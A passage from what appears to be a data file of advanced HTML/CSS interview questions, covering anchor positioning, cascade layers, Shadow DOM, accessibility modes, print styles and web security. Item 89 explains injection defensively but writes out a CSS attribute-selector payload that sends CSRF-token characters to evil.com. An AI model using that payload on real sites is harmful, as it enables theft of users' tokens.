    answer: "CSS Anchor Positioning lets tooltips, popovers, and menus declaratively tether themselves to any trigger element anywhere in the DOM (`anchor-name: --trigger`, `position-anchor: --trigger`, `position-area: top`) without JS `getBoundingClientRect()` measurements or Popper/Floating-UI positioning math—complete with `@position-try` flip fallbacks when hitting viewport edges.",
    code: `.trigger { anchor-name: --menu-btn; }
.tooltip {
  position: fixed;
  position-anchor: --menu-btn;
  position-area: bottom span-right;
  position-try-fallbacks: flip-block;
}`,
    language: "css",
    keyTakeaway: "CSS Anchor Positioning replaces heavy JS positioning libraries for tooltips and Top-Layer popovers."
  },
  {
    id: "html-css-hard-048",
    number: 48,
    topic: "Modern CSS & Selectors",
    question: "How do CSS Scroll-Driven Animations (`scroll()` and `view()`) run smoothly without JS scroll listeners?",
    answer: "`animation-timeline: scroll()` drives a `@keyframes` animation's progress directly from a scroll container's scroll percentage (0%–100%), while `animation-timeline: view()` drives progress based on an element's visibility crossing the scrollport. Because they hook directly into the browser compositor, animations stay silky smooth even when the JS main thread is busy.",
    code: `.reading-progress {
  transform-origin: left;
  animation: grow-bar linear;
  animation-timeline: scroll();
}
@keyframes grow-bar { from { scale: 0 1; } to { scale: 1 1; } }`,
    language: "css",
    keyTakeaway: "Use `animation-timeline: scroll()` / `view()` for parallax and progress bars on the compositor thread without `scroll` event listeners."
  },
  {
    id: "html-css-hard-049",
    number: 49,
    topic: "Modern CSS & Selectors",
    question: "How does the View Transitions API (`startViewTransition` and `view-transition-name`) animate DOM state changes?",
    answer: "Calling `document.startViewTransition(() => updateDOM())` captures a screenshot of the old state, runs your DOM update, captures the new state, and smoothly cross-fades/morphs matching elements tagged with identical `view-transition-name` values via pseudo-elements (`::view-transition-old(card)` and `::view-transition-new(card)`).",
    code: `.hero-thumb {
  view-transition-name: active-hero;
}
::view-transition-group(active-hero) {
  animation-duration: 300ms;
}`,
    language: "css",
    keyTakeaway: "Each visible element in a transition must have a *unique* `view-transition-name` so the browser can morph old-to-new snapshots."
  },
  {
    id: "html-css-hard-050",
    number: 50,
    topic: "Modern CSS & Selectors",
    question: "When should you use `text-wrap: balance` vs `text-wrap: pretty`?",
    answer: "`text-wrap: balance` equalizes line lengths across multi-line headings/captions so the final line isn't a single dangling word (limited by browsers to ~4–6 lines for layout performance). `text-wrap: pretty` optimizes line breaks primarily on the last few lines of longer body paragraphs to prevent single-word typographic orphans without slowing down layout.",
    code: `h1, h2, h3 { text-wrap: balance; }
p { text-wrap: pretty; }`,
    language: "css",
    keyTakeaway: "Apply `text-wrap: balance` to short headings and `text-wrap: pretty` to body paragraphs."
  },
  {
    id: "html-css-hard-051",
    number: 51,
    topic: "Modern CSS & Selectors",
    question: "How does `light-dark(lightColor, darkColor)` simplify CSS theming?",
    answer: "Paired with `color-scheme: light dark`, the CSS `light-dark(#ffffff, #0f172a)` function automatically picks the first color in light mode and the second in dark mode—eliminating duplicated `@media (prefers-color-scheme: dark)` blocks and easily supporting manual theme toggles by switching `color-scheme: dark` on `:root`.",
    code: `:root {
  color-scheme: light dark;
  --surface: light-dark(#f8fafc, #0f172a);
  --text: light-dark(#0f172a, #f8fafc);
}`,
    language: "css",
    keyTakeaway: "`light-dark()` pairs with `color-scheme` to express both light and dark tokens inline on one line."
  },
  {
    id: "html-css-hard-052",
    number: 52,
    topic: "Modern CSS & Selectors",
    question: "How do `color-mix()` and CSS Relative Color Syntax generate dynamic theme palettes?",
    answer: "`color-mix(in oklch, var(--brand) 80%, black)` mixes two colors in a specified color space at runtime. Relative Color Syntax (`oklch(from var(--brand) calc(l - 0.1) c h)`) decomposes an existing CSS variable color into channels (`l`, `c`, `h`, `alpha`) so you can compute hover states or translucent overlays directly from one base token.",
    code: `.btn {
  --brand: #2563eb;
  background: var(--brand);
}
.btn:hover {
  background: oklch(from var(--brand) calc(l - 0.08) c h);
}`,
    language: "css",
    keyTakeaway: "Relative color syntax and `color-mix()` eliminate hardcoding hover/alpha variants for every brand token."
  },
  {
    id: "html-css-hard-053",
    number: 53,
    topic: "Modern CSS & Selectors",
    question: "Why is `oklch()` superior to `hsl()` for accessible color systems and gradients?",
    answer: "`hsl()` is not perceptually uniform: yellow at `50%` lightness looks blindingly bright compared to blue at `50%` lightness, breaking contrast ratios across hues. `oklch(lightness chroma hue)` is perceptually uniform (constant `L` yields consistent human-perceived brightness and predictable WCAG contrast) and accesses vivid wide-gamut P3 colors on modern screens without muddy gray gradient midpoints.",
    keyTakeaway: "Use `oklch()` for design-system color scales so equal lightness steps maintain predictable contrast across all hues."
  },
  {
    id: "html-css-hard-054",
    number: 54,
    topic: "Modern CSS & Selectors",
    question: "What does `interpolate-size: allow-keywords` / `calc-size(auto, ...)` unlock for CSS animations?",
    answer: "Historically CSS could not interpolate intrinsic keywords like `auto`, `min-content`, or `max-content`. Setting `interpolate-size: allow-keywords` on `:root` (or using `calc-size(auto, size)`) lets `height: 0` transition directly and smoothly to `height: auto` without Grid `0fr` wrappers or JavaScript `scrollHeight` reads.",
    code: `:root { interpolate-size: allow-keywords; }
.panel { height: 0; overflow: hidden; transition: height 250ms ease; }
.panel.open { height: auto; }`,
    language: "css",
    keyTakeaway: "`interpolate-size: allow-keywords` enables native transitions to `height: auto` in progressive-enhancement browsers."
  },
  {
    id: "html-css-hard-055",
    number: 55,
    topic: "Cascade Architecture",
    question: "How does `@layer` invert `!important` priority compared to normal declarations?",
    answer: "For normal rules, later layers beat earlier layers (`utilities` beats `components`). For `!important` declarations, the cascade **reverses** layer order: an `!important` rule in an *earlier* layer (`reset` or `base`) beats an `!important` rule in a *later* layer (`utilities`)—allowing protective accessibility/reset invariants to stay unbreakable.",
    keyTakeaway: "Normal `@layer` rules: later layer wins. `!important` `@layer` rules: earlier layer wins (mirroring user-agent `!important` logic)."
  },
  {
    id: "html-css-hard-056",
    number: 56,
    topic: "Cascade Architecture",
    question: "How can you place third-party CSS libraries inside a low-priority `@layer` without editing their source?",
    answer: "Use the `layer()` function directly on `@import` at the top of your main CSS entry point (e.g., `@import url(\"vendor.css\") layer(vendor);`). Every rule inside that third-party stylesheet—even high-specificity IDs—is cleanly boxed inside `vendor`, letting your later layers override it effortlessly.",
    code: `@layer reset, vendor, components, utilities;
@import url("./third-party-datepicker.css") layer(vendor);`,
    language: "css",
    keyTakeaway: "`@import \"...\" layer(vendor)` tames aggressive third-party selector specificity in one line."
  },
  {
    id: "html-css-hard-057",
    number: 57,
    topic: "Cascade Architecture",
    question: "How does `all: revert-layer` behave inside a multi-layer design system?",
    answer: "`revert-layer` rolls a property back to whatever value was declared in an *earlier* `@layer` (or user-agent styles if no earlier layer set it). Inside `@layer components`, setting `all: revert-layer` strips component styling while preserving your `@layer reset` and `@layer base` defaults.",
    keyTakeaway: "`revert-layer` undoes styles back to the previous cascade layer without wiping out your base reset."
  },
  {
    id: "html-css-hard-058",
    number: 58,
    topic: "Cascade Architecture",
    question: "Why might a CSS architecture combine `@layer` with `:where()`?",
    answer: "Inside a single `@layer` (such as `@layer components`), specificity still decides ties between two rules in that same layer. Wrapping complex base selectors inside `:where(.btn:not([disabled]))` drops their in-layer specificity to `(0, 0, 0)`, making component variants and overrides predictable inside the same layer.",
    keyTakeaway: "`@layer` isolates cross-tier priority; `:where()` keeps intra-layer specificity near zero."
  },
  {
    id: "html-css-hard-059",
    number: 59,
    topic: "Cascade Architecture",
    question: "Compare zero-runtime CSS architectures (CSS Modules, Tailwind/atomic utilities, Vanilla Extract) vs runtime CSS-in-JS.",
    answer: "Runtime CSS-in-JS injects `<style>` tags during React render, adding JS bundle weight, hydration overhead, and style recalculation costs (and complicates React Server Components). Zero-runtime approaches (CSS Modules, atomic utility CSS, compile-time CSS-in-JS) emit static `.css` files cached by CDNs with zero JS runtime cost.",
    keyTakeaway: "Prefer static/zero-runtime CSS (CSS Modules, `@layer` + tokens, or atomic utilities) for SSR and INP performance."
  },
  {
    id: "html-css-hard-060",
    number: 60,
    topic: "Cascade Architecture",
    question: "How does `field-sizing: content` auto-resize `<textarea>` and `<input>` elements natively?",
    answer: "Traditionally `<textarea>` needed JavaScript listening to `input` events to adjust `style.height = scrollHeight + 'px'`. Setting `field-sizing: content` makes `<textarea>`, `<input>`, and `<select>` grow and shrink automatically to fit their typed value—bounded safely by `min-height`/`max-height` or `min-width`/`max-width`.",
    code: `textarea.auto-grow {
  field-sizing: content;
  min-height: 3lh;
  max-height: 12lh;
}`,
    language: "css",
    keyTakeaway: "`field-sizing: content` paired with `lh` (line-height units) gives zero-JS auto-expanding textareas."
  },
  {
    id: "html-css-hard-061",
    number: 61,
    topic: "Cascade Architecture",
    question: "What does the `lh` CSS unit measure and where is it uniquely useful?",
    answer: "`1lh` equals the computed `line-height` of the element (`1rlh` for root `<html>`). It makes vertical rhythm effortless—for example, `min-height: 3lh` sizes a textarea to exactly 3 lines of text, and `height: 1lh` aligns an inline SVG icon cleanly to one line of adjacent text regardless of font size.",
    keyTakeaway: "`lh` and `rlh` tie spacing and icon dimensions directly to computed typographic line height."
  },
  {
    id: "html-css-hard-062",
    number: 62,
    topic: "Cascade Architecture",
    question: "How do `writing-mode: vertical-rl` and CSS Logical Properties interact?",
    answer: "When `writing-mode` switches from `horizontal-tb` to `vertical-rl` (e.g., traditional East Asian vertical text or rotated sidebar labels), the **inline** axis rotates to run vertically and the **block** axis runs horizontally right-to-left. Logical properties (`inline-size`, `block-size`, `padding-inline`, `margin-block`) automatically rotate with `writing-mode`, unlike `width` and `height`.",
    keyTakeaway: "`inline-size` always follows the text reading axis; `width` stays locked to the physical horizontal axis."
  },
  {
    id: "html-css-hard-063",
    number: 63,
    topic: "Cascade Architecture",
    question: "What is `scroll-snap-stop: always` used for in multi-slide carousels?",
    answer: "By default (`scroll-snap-stop: normal`), a fast trackpad flick or touch swipe can fly past 4 or 5 carousel slides in one momentum scroll. Setting `scroll-snap-stop: always` on individual slides forces the scroll container to stop on every slide boundary without skipping slides.",
    keyTakeaway: "Use `scroll-snap-stop: always` on story/onboarding carousels where users shouldn't accidentally skip cards on fast swipes."
  },
  {
    id: "html-css-hard-064",
    number: 64,
    topic: "Cascade Architecture",
    question: "How does `scroll-padding-top` differ from `scroll-margin-top`?",
    answer: "`scroll-margin-top` is set on the *target child element* being scrolled into view. `scroll-padding-top` is set on the *scroll container itself* (such as `html` or a scrollable pane) to reserve uniform breathing room across all scroll-to-anchor and scroll-snap operations inside that container.",
    code: `html {
  scroll-padding-top: 5rem; /* Keeps fixed 4.5rem navbar clear of all #hash jumps */
}`,
    language: "css",
    keyTakeaway: "Set `scroll-padding-top` once on the scroll container (`html`) instead of repeating `scroll-margin-top` on every heading."
  },
  {
    id: "html-css-hard-065",
    number: 65,
    topic: "Cascade Architecture",
    question: "How does `caret-color` improve accessibility and polish on dark inputs?",
    answer: "`caret-color` sets the color of the blinking text insertion cursor inside `<input>`, `<textarea>`, and `[contenteditable]` elements independently of `color`, ensuring high contrast on custom-themed dark or colored inputs (and `caret-color: transparent` hides it when building custom code editors).",
    keyTakeaway: "Adjust `caret-color` explicitly if custom input themes reduce cursor visibility."
  },
  {
    id: "html-css-hard-066",
    number: 66,
    topic: "Cascade Architecture",
    question: "What is an anonymous `@layer` and why do design systems use it?",
    answer: "Writing `@layer { ... }` without a name creates a unique anonymous layer appended at that point in layer order. Because it cannot be named later, rules inside it can never be extended or targeted out-of-order by external stylesheets—useful for bundling internal reset/override chunks safely.",
    keyTakeaway: "Named `@layer` blocks are open for later appends; anonymous `@layer { ... }` blocks are sealed."
  },
  {
    id: "html-css-hard-067",
    number: 67,
    topic: "Web Components & Shadow DOM",
    question: "How does Shadow DOM style encapsulation work, and what pierces the shadow boundary?",
    answer: "Styles defined inside a Shadow Root (`<style>` or `adoptedStyleSheets`) apply exclusively to elements inside that Shadow Root—never leaking out to the host page—while external page class/tag selectors cannot reach inside the Shadow Root. However, **inherited CSS properties** (`color`, `font-family`, `line-height`) and **CSS Custom Properties** (`--brand-color`) *do* pierce the boundary and inherit into Shadow DOM.",
    keyTakeaway: "Shadow DOM blocks external selectors, but inherited typography and `--custom-properties` flow right through."
  },
  {
    id: "html-css-hard-068",
    number: 68,
    topic: "Web Components & Shadow DOM",
    question: "Explain `:host`, `:host(<selector>)`, and `:host-context(<selector>)` inside Shadow DOM.",
    answer: "Inside a Shadow Root stylesheet, `:host` targets the custom element host itself (`<my-card>`). `:host(.active)` matches the host only when it carries `.active` (or `[disabled]`). `:host-context(.dark-theme)` matches the host if *any* light-DOM ancestor above it matches `.dark-theme` (note: Firefox has resisted `:host-context`, so prefer CSS variables or `:host`).",
    code: `:host { display: block; border: 1px solid #e2e8f0; }
:host([disabled]) { opacity: 0.5; pointer-events: none; }`,
    language: "css",
    keyTakeaway: "Outer page styles override `:host` styles automatically because external author styles beat internal `:host` rules."
  },
  {
    id: "html-css-hard-069",
    number: 69,
    topic: "Web Components & Shadow DOM",
    question: "What are the strict limitations of the `::slotted()` pseudo-element?",
    answer: "Elements passed into a Web Component's `<slot>` actually remain in the Light DOM, so `::slotted(p)` lets Shadow DOM style them minimally. However, `::slotted()` can **only** select top-level slotted nodes—it cannot chain descendant combinators like `::slotted(.card) .title` or `::slotted(ul li)`—and page Light DOM styles have higher priority than `::slotted()`.",
    code: `::slotted(h2) {
  margin-top: 0;
  color: var(--heading-color, inherit);
}`,
    language: "css",
    keyTakeaway: "`::slotted()` only accepts simple/compound selectors targeting the direct slotted child, never nested descendants."
  },
  {
    id: "html-css-hard-070",
    number: 70,
    topic: "Web Components & Shadow DOM",
    question: "How do `part` and `::part()` expose Shadow DOM internals safely for external styling?",
    answer: "Adding `part=\"label\"` to an internal Shadow DOM element allows page CSS to style that specific element via `my-button::part(label) { font-weight: 700; }`, without exposing internal DOM structure or allowing descendant selectors (`::part(label) span` is forbidden). Nested Web Components forward inner parts upward using `exportparts=\"label\"`.",
    code: `/* External page CSS styling an exposed shadow part */
my-input::part(field) {
  border-radius: 8px;
  border-color: #6366f1;
}`,
    language: "css",
    keyTakeaway: "Combine CSS Custom Properties (tokens) and `::part()` (structural hooks) to theme Web Components cleanly."
  },
  {
    id: "html-css-hard-071",
    number: 71,
    topic: "Web Components & Shadow DOM",
    question: "Why are Constructable Stylesheets (`adoptedStyleSheets`) better than `<style>` tags inside Web Components?",
    answer: "Embedding `<style>` inside every Shadow Root duplicates and parses the CSS string once per component instance in memory (e.g., 500 `<my-badge>` instances = 500 parsed stylesheets). Creating one `const sheet = new CSSStyleSheet(); sheet.replaceSync(...)` and assigning `shadowRoot.adoptedStyleSheets = [sheet]` shares a single parsed stylesheet object across all instances.",
    code: `const sheet = new CSSStyleSheet();
sheet.replaceSync(\`:host { display: inline-flex; padding: 0.25rem 0.5rem; }\`);

class MyBadge extends HTMLElement {
  constructor() {
    super();
    this.attachShadow({ mode: "open" }).adoptedStyleSheets = [sheet];
  }
}`,
    language: "javascript",
    keyTakeaway: "`adoptedStyleSheets` shares one parsed `CSSStyleSheet` across thousands of Shadow DOM instances with minimal memory."
  },
  {
    id: "html-css-hard-072",
    number: 72,
    topic: "Web Components & Shadow DOM",
    question: "What is Declarative Shadow DOM (`<template shadowrootmode=\"open\">`), and what SSR problem does it fix?",
    answer: "Historically, Web Components required JavaScript (`attachShadow()`) to attach a Shadow Root, meaning SSR HTML rendered blank or flashed unstyled Light DOM before hydration (FOUC). Declarative Shadow DOM lets the server stream `<template shadowrootmode=\"open\">` directly in HTML so the browser parses and renders the Shadow Root immediately with zero JavaScript.",
    code: `<user-card>
  <template shadowrootmode="open">
    <style>:host { display: block; border: 1px solid #cbd5e1; }</style>
    <slot name="name"></slot>
  </template>
  <span slot="name">Ada Lovelace</span>
</user-card>`,
    language: "html",
    keyTakeaway: "Declarative Shadow DOM enables zero-JS, zero-FOUC Server-Side Rendering for Web Components."
  },
  {
    id: "html-css-hard-073",
    number: 73,
    topic: "Web Components & Shadow DOM",
    question: "How do `<slot>` fallback content and named slots work in Shadow DOM?",
    answer: "An unnamed `<slot></slot>` catches any light-DOM children without a `slot` attribute. Named slots (`<slot name=\"icon\"></slot>`) receive children marked `slot=\"icon\"`. Anything placed inside `<slot>Default Label</slot>` renders automatically as fallback content whenever no matching Light DOM nodes are assigned.",
    keyTakeaway: "Children inside `<slot>...</slot>` act as built-in default fallback content when the consumer omits slotted nodes."
  },
  {
    id: "html-css-hard-074",
    number: 74,
    topic: "Web Components & Shadow DOM",
    question: "Why do `aria-labelledby=\"my-id\"` and `<label for=\"my-id\">` break across Shadow DOM boundaries?",
    answer: "ID references (`for`, `aria-labelledby`, `aria-describedby`, `aria-controls`) are strictly scoped to the same tree (either Light DOM or inside the same Shadow Root) for encapsulation. A `<label for=\"email\">` in Light DOM cannot associate with an `<input id=\"email\">` hidden inside a Shadow Root without `ElementInternals` or newer cross-root ARIA delegation APIs.",
    keyTakeaway: "Keep `<label>` and `<input>` in the same DOM scope, or use `ElementInternals` / `aria-label` forwarding for custom controls."
  },
  {
    id: "html-css-hard-075",
    number: 75,
    topic: "Web Components & Shadow DOM",
    question: "How does `ElementInternals` let a Shadow-DOM Web Component participate in native `<form>` submission and validation?",
    answer: "Setting `static formAssociated = true` on a Custom Element class and calling `this.attachInternals()` exposes `setFormValue()` (to submit values in `FormData`), `setValidity()` (to integrate with native `:invalid` and `checkValidity()`), and default ARIA role/state semantics (`internals.role`, `internals.ariaChecked`).",
    code: `class CustomToggle extends HTMLElement {
  static formAssociated = true;
  constructor() {
    super();
    this.internals = this.attachInternals();
    this.internals.role = "switch";
  }
}`,
    language: "javascript",
    keyTakeaway: "`ElementInternals` makes custom Shadow DOM controls first-class native `<form>` participants."
  },
  {
    id: "html-css-hard-076",
    number: 76,
    topic: "Web Components & Shadow DOM",
    question: "What are Custom States (`:state(...)`) in Web Components?",
    answer: "Via `this.internals.states.add('checked')`, a Web Component can expose internal boolean states to external CSS via `my-toggle:state(checked) { ... }`—working just like native `:checked` or `:disabled` without polluting the element's public HTML attributes (`class` or `data-*`).",
    keyTakeaway: "`ElementInternals.states` + `:state()` lets custom elements expose clean CSS pseudo-classes instead of mutating external classes."
  },
  {
    id: "html-css-hard-077",
    number: 77,
    topic: "Web Components & Shadow DOM",
    question: "What is the difference between `mode: 'open'` and `mode: 'closed'` in `attachShadow()`?",
    answer: "`mode: 'open'` exposes `element.shadowRoot` to external JavaScript for inspection, testing, and DOM access. `mode: 'closed'` makes `element.shadowRoot` return `null` externally—providing weak privacy (not security, since `attachShadow` can be monkey-patched) while breaking testing libraries and debugging tools.",
    keyTakeaway: "Always use `mode: 'open'` unless building a specialized widget; `'closed'` is encapsulation convention, not a security boundary."
  },
  {
    id: "html-css-hard-078",
    number: 78,
    topic: "Web Components & Shadow DOM",
    question: "Why should you avoid `@import` inside Shadow DOM `<style>` tags?",
    answer: "Using `@import` inside a Shadow Root triggers asynchronous stylesheet fetching *after* the component mounts, causing FOUC on each component instantiation and blocking render inside the shadow tree. Prefer Constructable Stylesheets (`adoptedStyleSheets`) or inlined critical styles.",
    keyTakeaway: "Share CSS via `adoptedStyleSheets` across Shadow Roots rather than `@import` inside component `<style>` tags."
  },
  {
    id: "html-css-hard-079",
    number: 79,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What is CSS Houdini, and which Houdini APIs are production-ready vs Chromium-only?",
    answer: "CSS Houdini is a suite of low-level APIs exposing the browser's CSS engine. **Properties & Values (`@property` / `CSS.registerProperty`)** has broad cross-browser support for typed custom properties. **CSS Typed OM (`attributeStyleMap`)** and **CSS Paint API (`paint()`)** work in Chromium/Edge but lack full Firefox/Safari parity—requiring progressive fallbacks.",
    keyTakeaway: "`@property` is cross-browser ready; treat Paint Worklets and Layout APIs as progressive enhancements."
  },
  {
    id: "html-css-hard-080",
    number: 80,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does the CSS Paint API (`CSS.paintWorklet`) work conceptually?",
    answer: "The Paint API lets you register a custom JS Canvas-like painter class inside an isolated Paint Worklet (`registerPaint('squircle', class { paint(ctx, size, props) { ... } })`) and invoke it directly in CSS via `background-image: paint(squircle)`. It re-renders automatically when responsive CSS sizes or observed custom properties change.",
    keyTakeaway: "Paint Worklets generate resolution-independent procedural backgrounds on demand without cluttering the DOM."
  },
  {
    id: "html-css-hard-081",
    number: 81,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does the CSS Typed OM (`element.attributeStyleMap`) improve upon string-based `element.style`?",
    answer: "`element.style.opacity = '0.5'` and `getComputedStyle(el)` serialize and re-parse strings on every read/write. Typed OM (`el.attributeStyleMap.set('transform', new CSSTranslate(CSS.px(10), CSS.px(0)))`) reads and writes structured numeric CSS objects directly—avoiding string parsing overhead in high-frequency JS animations.",
    keyTakeaway: "Typed OM eliminates string-parsing/concatenation overhead for heavy JS-driven CSS updates where supported."
  },
  {
    id: "html-css-hard-082",
    number: 82,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `@media (forced-colors: active)` (Windows High Contrast Mode) affect your CSS, and how should you design for it?",
    answer: "When Forced Colors Mode is active, the OS overrides all author `color`, `background-color`, `box-shadow`, and `border-color` values with user-chosen high-contrast system colors (`Canvas`, `CanvasText`, `LinkText`, `Highlight`, `ButtonText`). Decorative `box-shadow` focus rings or background-only buttons disappear! Always keep transparent borders (`border: 2px solid transparent`) on buttons/cards and use `currentColor` on inline SVG icons.",
    code: `.card {
  border: 1px solid transparent; /* Invisible normally, crisp solid border in Forced Colors Mode */
}
@media (forced-colors: active) {
  .btn-primary:focus-visible {
    outline: 2px solid Highlight;
  }
}`,
    language: "css",
    keyTakeaway: "Adding `border: 1px solid transparent` to cards/buttons ensures crisp boundaries in Windows High Contrast Mode because `box-shadow` is stripped."
  },
  {
    id: "html-css-hard-083",
    number: 83,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "When is `forced-color-adjust: none` appropriate—and why is using it broadly an accessibility failure?",
    answer: "Using `forced-color-adjust: none` globally defeats the user's high-contrast accessibility OS settings, making your site unreadable for low-vision users. Only apply `forced-color-adjust: none` to isolated elements where exact color *is* the data itself—such as a paint/theme color-picker swatch or product color sample.",
    code: `.color-swatch {
  forced-color-adjust: none;
}`,
    language: "css",
    keyTakeaway: "Reserve `forced-color-adjust: none` strictly for color swatches where overriding the color destroys meaning."
  },
  {
    id: "html-css-hard-084",
    number: 84,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What do `@media (prefers-contrast: more)` and `@media (prefers-reduced-transparency: reduce)` target?",
    answer: "`prefers-contrast: more` detects users who enabled OS 'Increase Contrast' (without full Forced Colors), letting you darken borders, remove faint grays, and sharpen focus outlines. `prefers-reduced-transparency: reduce` detects users who struggle with blurry/translucent text over busy backgrounds, letting you replace `backdrop-filter` glassmorphism with solid opaque backgrounds.",
    code: `@media (prefers-reduced-transparency: reduce) {
  .glass-modal {
    background: #ffffff;
    backdrop-filter: none;
  }
}`,
    language: "css",
    keyTakeaway: "Replace translucent glassmorphism with solid opaque surfaces inside `@media (prefers-reduced-transparency: reduce)`."
  },
  {
    id: "html-css-hard-085",
    number: 85,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How do you build a clean `@media print` stylesheet using `@page`, `break-inside`, and `print-color-adjust`?",
    answer: "In `@media print`, hide navigation/toolbars (`nav, .no-print { display: none; }`), set paper margins with `@page { margin: 1.5cm; }`, prevent headings from sitting stranded at page bottoms (`h2, h3 { break-after: avoid; }`), keep figures/cards whole (`figure, tr { break-inside: avoid; }`), and use `print-color-adjust: exact` sparingly on color-coded charts/badges so browsers don't strip background fills.",
    code: `@media print {
  @page { margin: 1.5cm; }
  nav, .sidebar { display: none; }
  h2, h3 { break-after: avoid; }
  figure, .invoice-row { break-inside: avoid; }
  a[href^="http"]::after { content: " (" attr(href) ")"; font-size: 0.85em; }
}`,
    language: "css",
    keyTakeaway: "Use `break-after: avoid` on headings, `break-inside: avoid` on cards/tables, and print full link URLs via `attr(href)`."
  },
  {
    id: "html-css-hard-086",
    number: 86,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Why do Flexbox and CSS Grid multi-column layouts sometimes clip or drop pages when printing?",
    answer: "Some browser print engines historically struggled to paginate across tall single Flex/Grid containers, clipping overflowing content on page 1 instead of splitting onto page 2. Inside `@media print`, resetting outer multi-column Flex/Grid page shells back to `display: block` guarantees reliable multi-page pagination.",
    keyTakeaway: "Reset outer layout shells from `flex`/`grid` to `display: block` inside `@media print` so pages paginate cleanly."
  },
  {
    id: "html-css-hard-087",
    number: 87,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "Compare the HTML Popover API (`popover=\"auto\"` / `popover=\"manual\"`) with `<dialog>.showModal()`.",
    answer: "Both render in the browser's Top Layer above all `z-index` values. `<dialog>.showModal()` makes the background page `inert` (true modal blocking) and is ideal for confirmations/forms requiring action. `[popover=\"auto\"]` (triggered declaratively with `popovertarget=\"id\"`) is **non-modal**: it supports automatic light-dismiss (clicking outside or pressing `Escape` closes it) and automatically closes other open `auto` popovers—ideal for dropdowns, tooltips, and menus.",
    code: `<button type="button" popovertarget="help-tip">Info</button>
<div id="help-tip" popover="auto">Keyboard shortcut: Ctrl + K</div>`,
    language: "html",
    keyTakeaway: "Use `<dialog>.showModal()` for blocking modals (`inert` background); use `popover=\"auto\"` for light-dismissing menus and tooltips."
  },
  {
    id: "html-css-hard-088",
    number: 88,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `popover=\"manual\"` differ from `popover=\"auto\"`?",
    answer: "`popover=\"auto\"` enforces single-open-stack exclusivity and closes automatically when clicking outside (light dismiss) or pressing Escape. `popover=\"manual\"` disables both light-dismiss and auto-closing other popovers—multiple manual popovers can stay visible simultaneously (ideal for stacked toast notifications) until explicitly closed.",
    keyTakeaway: "`popover=\"auto\"` = light-dismiss menus; `popover=\"manual\"` = persistent notifications/toasts."
  },
  {
    id: "html-css-hard-089",
    number: 89,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How can raw user-controlled HTML or CSS lead to XSS or CSS data exfiltration attacks?",
    answer: "Beyond `<script>` tags, HTML XSS occurs via inline event handlers (`<img onerror=\"...\">`), `javascript:` URLs in `<a href>` or `<iframe src>`, and unescaped `<iframe srcdoc>`. Even pure CSS injection allows data exfiltration: attackers inject attribute selectors (`input[value^=\"a\"] { background: url(https://evil.com/?c=a); }`) to leak CSRF tokens character-by-character. Always sanitize HTML/URLs server-side and enforce strict CSP.",
    keyTakeaway: "Never trust user-supplied CSS or `href`/`src` URLs—validate URL schemes (`https:` only) and sanitize HTML with allowlists."
  },
  {
    id: "html-css-hard-090",
    number: 90,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does Content Security Policy (`style-src`) affect inline `<style>` tags and `style=\"...\"` attributes?",
    answer: "A strict CSP without `'unsafe-inline'` blocks both inline `<style>` blocks and HTML `style=\"...\"` attributes (often breaking naive Critical CSS or JS libraries that mutate `el.style`). To stay secure while permitting Critical CSS, attach a per-request cryptographic `nonce` (`<style nonce=\"...\">`) matching the `style-src 'nonce-...'` header, or use CSS classes + `CSSStyleSheet` APIs.",
    keyTakeaway: "Avoid `'unsafe-inline'` in CSP `style-src`; use cryptographic `nonce` attributes on server-inlined `<style>` blocks."
  },
  {
    id: "html-css-hard-091",
    number: 91,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What do `integrity` (SRI) and `crossorigin=\"anonymous\"` protect against on `<link>` and `<script>`?",
    answer: "Subresource Integrity (`integrity=\"sha384-...\"`) provides a cryptographic hash of a third-party CDN stylesheet or script. If the CDN is compromised and serves tampered bytes, the browser verifies the hash mismatch and refuses to execute/apply the asset. `crossorigin=\"anonymous\"` is required on cross-origin `<link>`/`<script>` elements so CORS allows inspecting the response for SRI hashing.",
    code: `<link
  rel="stylesheet"
  href="https://cdn.example.com/lib.min.css"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
/>`,
    language: "html",
    keyTakeaway: "Always pair third-party CDN `<link>`/`<script>` tags with `integrity` hashes and `crossorigin=\"anonymous\"`."
  },
  {
    id: "html-css-hard-092",
    number: 92,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "How does `referrerpolicy` on `<a>`, `<img>`, and `<link>` protect user privacy?",
    answer: "`referrerpolicy` controls how much of the current page's URL is sent in the HTTP `Referer` header. `strict-origin-when-cross-origin` (modern browser default) sends the full path on same-origin requests but strips query strings/paths down to only the origin (`https://site.com/`) on cross-origin requests; `no-referrer` strips it completely for sensitive reset-token or private routes.",
    keyTakeaway: "Use `referrerpolicy=\"no-referrer\"` on sensitive authenticated or token-bearing pages."
  },
  {
    id: "html-css-hard-093",
    number: 93,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What is `<script type=\"importmap\">` and how does it work in native browser ES modules?",
    answer: "An Import Map is a JSON script placed in `<head>` before any `<script type=\"module\">` that maps bare module specifiers (like `'react'` or `'lodash-es'`) to full CDN or local URLs—allowing native browser ES modules to use clean imports without a bundler.",
    code: `<script type="importmap">
{
  "imports": {
    "dayjs": "/vendor/dayjs/index.mjs"
  }
}
</script>`,
    language: "html",
    keyTakeaway: "`<script type=\"importmap\">` must appear before any module script executes so bare specifiers resolve natively."
  },
  {
    id: "html-css-hard-094",
    number: 94,
    topic: "Houdini, A11y Modes & Edge Cases",
    question: "What does `blocking=\"render\"` do on `<script async>` or dynamically inserted `<link rel=\"stylesheet\">`?",
    answer: "By default, `<script async>` or `<link rel=\"stylesheet\">` injected via JS doesn't block initial rendering, which can cause a flash before a View Transition or theme script runs. Adding `blocking=\"render\"` explicitly pauses first paint until that critical script or stylesheet finishes loading.",
